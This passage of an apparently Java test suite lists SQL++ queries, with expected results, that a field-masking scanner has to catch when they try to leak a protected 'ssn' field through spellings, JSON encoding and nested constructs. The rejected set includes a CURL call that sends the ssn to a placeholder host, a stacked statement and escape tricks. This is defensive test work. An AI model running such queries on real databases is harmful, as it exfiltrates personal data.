                "SELECT ENCODE_JSON(d.x) AS s FROM (SELECT x FROM users x) d",
                "SELECT ENCODE_JSON(us) AS s FROM orders o NEST users us ON KEYS o.uid",
                "SELECT ENCODE_JSON(g) AS s FROM users u GROUP BY u.team GROUP AS g",
                "SELECT ENCODE_JSON((SELECT RAW x FROM users x)) AS s",
                "SELECT ENCODE_JSON(SELF) AS s FROM users u",
                "SELECT INFER_VALUE(users) AS s FROM users",
                "SELECT s FROM users u LET s = OBJECT_VALUES(u)");
        add(shapes, c, "s:*** ~v:***",
                "SELECT v AS s FROM users u UNNEST OBJECT_VALUES(u) AS v");
        add(shapes, c, "s:*** ~p:***",
                "SELECT p.val AS s FROM users u UNNEST OBJECT_PAIRS(u) p");
        add(shapes, c, "s:*** ~t:***",
                "SELECT t.val AS s FROM users u, OBJECT_PAIRS(u) t");
        add(shapes, c, "s:*** ~vals:***",
                "SELECT d.vals AS s FROM (SELECT OBJECT_VALUES(x) AS vals FROM users x) d");
        add(shapes, c, "whole/value",
                "SELECT RAW OBJECT_VALUES(u) FROM users u",
                "SELECT RAW ENCODE_JSON(u) FROM users u",
                "SELECT VALUE TOKENS(u) FROM users u",
                "SELECT RAW v FROM users u UNNEST OBJECT_VALUES(u) v",
                "SELECT OBJECT_UNWRAP({'a': u}).* FROM users u",
                "SELECT p.* FROM users u UNNEST OBJECT_PAIRS(u) p");
    }

    private static void spellings(List<Shape> shapes) {
        var c = "spellings";
        add(shapes, c, "x:EMAIL",
                "SELECT u . ssn AS x FROM users u",
                "SELECT u./* c */ssn AS x FROM users u",
                "SELECT u.ssn -- c\n AS x FROM users u",
                "SELECT u.ssn/* c */AS/* d */x FROM users u",
                "SELECT\tu.ssn\tAS\tx\tFROM\tusers\tu",
                "SELECT u.ssn AS x\r\nFROM users u\r\n",
                "  \n SELECT u.ssn AS x FROM users u ;",
                "select u.ssn as x from users u",
                "SELECT u.`ssn` AS x FROM users u",
                "SELECT `u`.ssn AS `x` FROM users AS `u`",
                "SELECT `users`.`ssn` AS x FROM `users`",
                "SELECT u.ssn AS X FROM users u",
                "SELECT u.ssn AS x FROM `itest`.`_default`.`users` u",
                "SELECT `my u`.ssn AS x FROM users AS `my u`",
                "SELECT orders.ssn AS x FROM users AS orders");
        add(shapes, c, "my x:EMAIL",
                "SELECT u.`ssn` AS `my x` FROM users u");
        // a field of another spelling is another field to the server; the scan compares names
        // the way the mapper does, without case
        add(shapes, c, "x:EMAIL",
                "SELECT u.SSN AS x FROM users u",
                "SELECT u.`Ssn` AS x FROM users u");
        add(shapes, c, "s:***",
                "SELECT upper(u.ssn) AS s FROM users u",
                "SELECT `upper`(u.ssn) AS s FROM users u",
                "SELECT `encode_json`(u) AS s FROM users u",
                "SELECT ENCODE_JSON (u) AS s FROM users u",
                "SELECT ENCODE_JSON(/* c */u -- d\n) AS s FROM users u");
        add(shapes, c, "+follow",
                "SELECT `u` FROM users `u`",
                "SELECT u AS `ssn` FROM users u",
                "SELECT U FROM users U");
    }

    /**
     * Shapes the scan does not take apart — here a FROM term without an alias, which the server
     * refuses. Masked whole unless the statement names no masked field and holds nothing that
     * takes a document apart, when a masked value can only leave under its own name.
     */
    private static void notTakenApart(List<Shape> shapes) {
        var c = "not taken apart";
        add(shapes, c, "whole",
                "SELECT u.ssn AS x FROM users u, [1, 2]",
                "SELECT OBJECT_VALUES(u) AS s FROM users u, [1, 2]",
                "SELECT NTH_VALUE(u.ssn, 2) FROM FIRST OVER (ORDER BY u.name) AS s FROM users u");
        add(shapes, c, "whole/value",
                "SELECT RAW u.ssn FROM users u, [1, 2]",
                "SELECT u.* FROM users u, [1, 2] WHERE u.ssn = 'x'");
        add(shapes, c, "+follow",
                "SELECT u.name AS n FROM users u, [1, 2]",
                "SELECT u AS doc FROM users u, [1, 2]");
    }

    /**
     * {@code accounts} has an {@code ssn} of its own and no policy. Naming the field there is
     * traced all the same, and so is taking a document apart; a document of {@code accounts}
     * that is only moved is not one of {@code users}.
     */
    private static void otherKeyspace(List<Shape> shapes) {
        var c = "other keyspace";
        add(shapes, c, "untouched",
                "SELECT * FROM accounts",
                "SELECT a.* FROM accounts a",
                "SELECT RAW a FROM accounts a");
        add(shapes, c, "ssn:EMAIL",
                "SELECT a.name, a.ssn FROM accounts a");
        add(shapes, c, "x:EMAIL",
                "SELECT a.ssn AS x FROM accounts a",
                "SELECT x FROM accounts a LET x = a.ssn",
                "SELECT d.x FROM (SELECT a.ssn AS x FROM accounts a) d",
                "WITH c AS (SELECT a.ssn AS x FROM accounts a) SELECT c.x FROM c",
                "SELECT o.item AS x FROM orders o UNION SELECT a.ssn AS x FROM accounts a");
        add(shapes, c, "x:***",
                "SELECT UPPER(a.ssn) AS x FROM accounts a",
                "SELECT [a.ssn] AS x FROM accounts a");
        add(shapes, c, "whole/value",
                "SELECT RAW a.ssn FROM accounts a");
        add(shapes, c, "~ssn:EMAIL +tail",
                "SELECT d FROM (SELECT a.ssn FROM accounts a) d",
                "SELECT (SELECT a.ssn FROM accounts a) AS found");
        add(shapes, c, "+tail",
                "SELECT a FROM accounts a",
                "SELECT a AS doc FROM accounts a",
                "SELECT {'w': a} AS doc FROM accounts a",
                "SELECT [a] AS docs FROM accounts a",
                "SELECT * FROM accounts a JOIN orders o ON o.uid = a.owner");
        // taken apart, the document answers to every rule: its keyspace can no longer be told
        add(shapes, c, "s:***",
                "SELECT TOSTRING(a) AS s FROM accounts a",
                "SELECT OBJECT_VALUES(a) AS s FROM accounts a",
                "SELECT ENCODE_JSON(a) AS s FROM accounts a",
                "SELECT a.['ssn'] AS s FROM accounts a",
                "SELECT ARRAY v FOR v WITHIN a END AS s FROM accounts a",
                "SELECT ARRAY v FOR k:v IN a END AS s FROM accounts a");
        add(shapes, c, "whole/value",
                "SELECT RAW OBJECT_VALUES(a) FROM accounts a");
    }

    private static void rejected(List<Shape> shapes) {
        var c = "rejected";
        add(shapes, c, REJECTED,
                "(SELECT u.ssn AS x FROM users u)",
                "(SELECT u.name FROM users u) UNION (SELECT u.ssn FROM users u)",
                "FROM users u SELECT u.ssn AS x",
                "SELECT u.ssn AS x FROM users u; SELECT 1",
                "EXPLAIN SELECT u.ssn AS x FROM users u",
                "PREPARE p FROM SELECT u.ssn AS x FROM users u",
                "SELECT CURL('http://example.invalid/' || u.ssn) FROM users u",
                "SELECT k.name FROM system:keyspaces k",
                "SELECT u.`ss\\u006e` AS x FROM users u",
                "SELECT u.ssn AS x FROM users u -- c\rWHERE TRUE");
    }

    private static void add(List<Shape> shapes, String category, String expected,
                            String... statements) {
        for (var statement : statements) {
            shapes.add(new Shape(category, expected, statement));
        }
    }
}
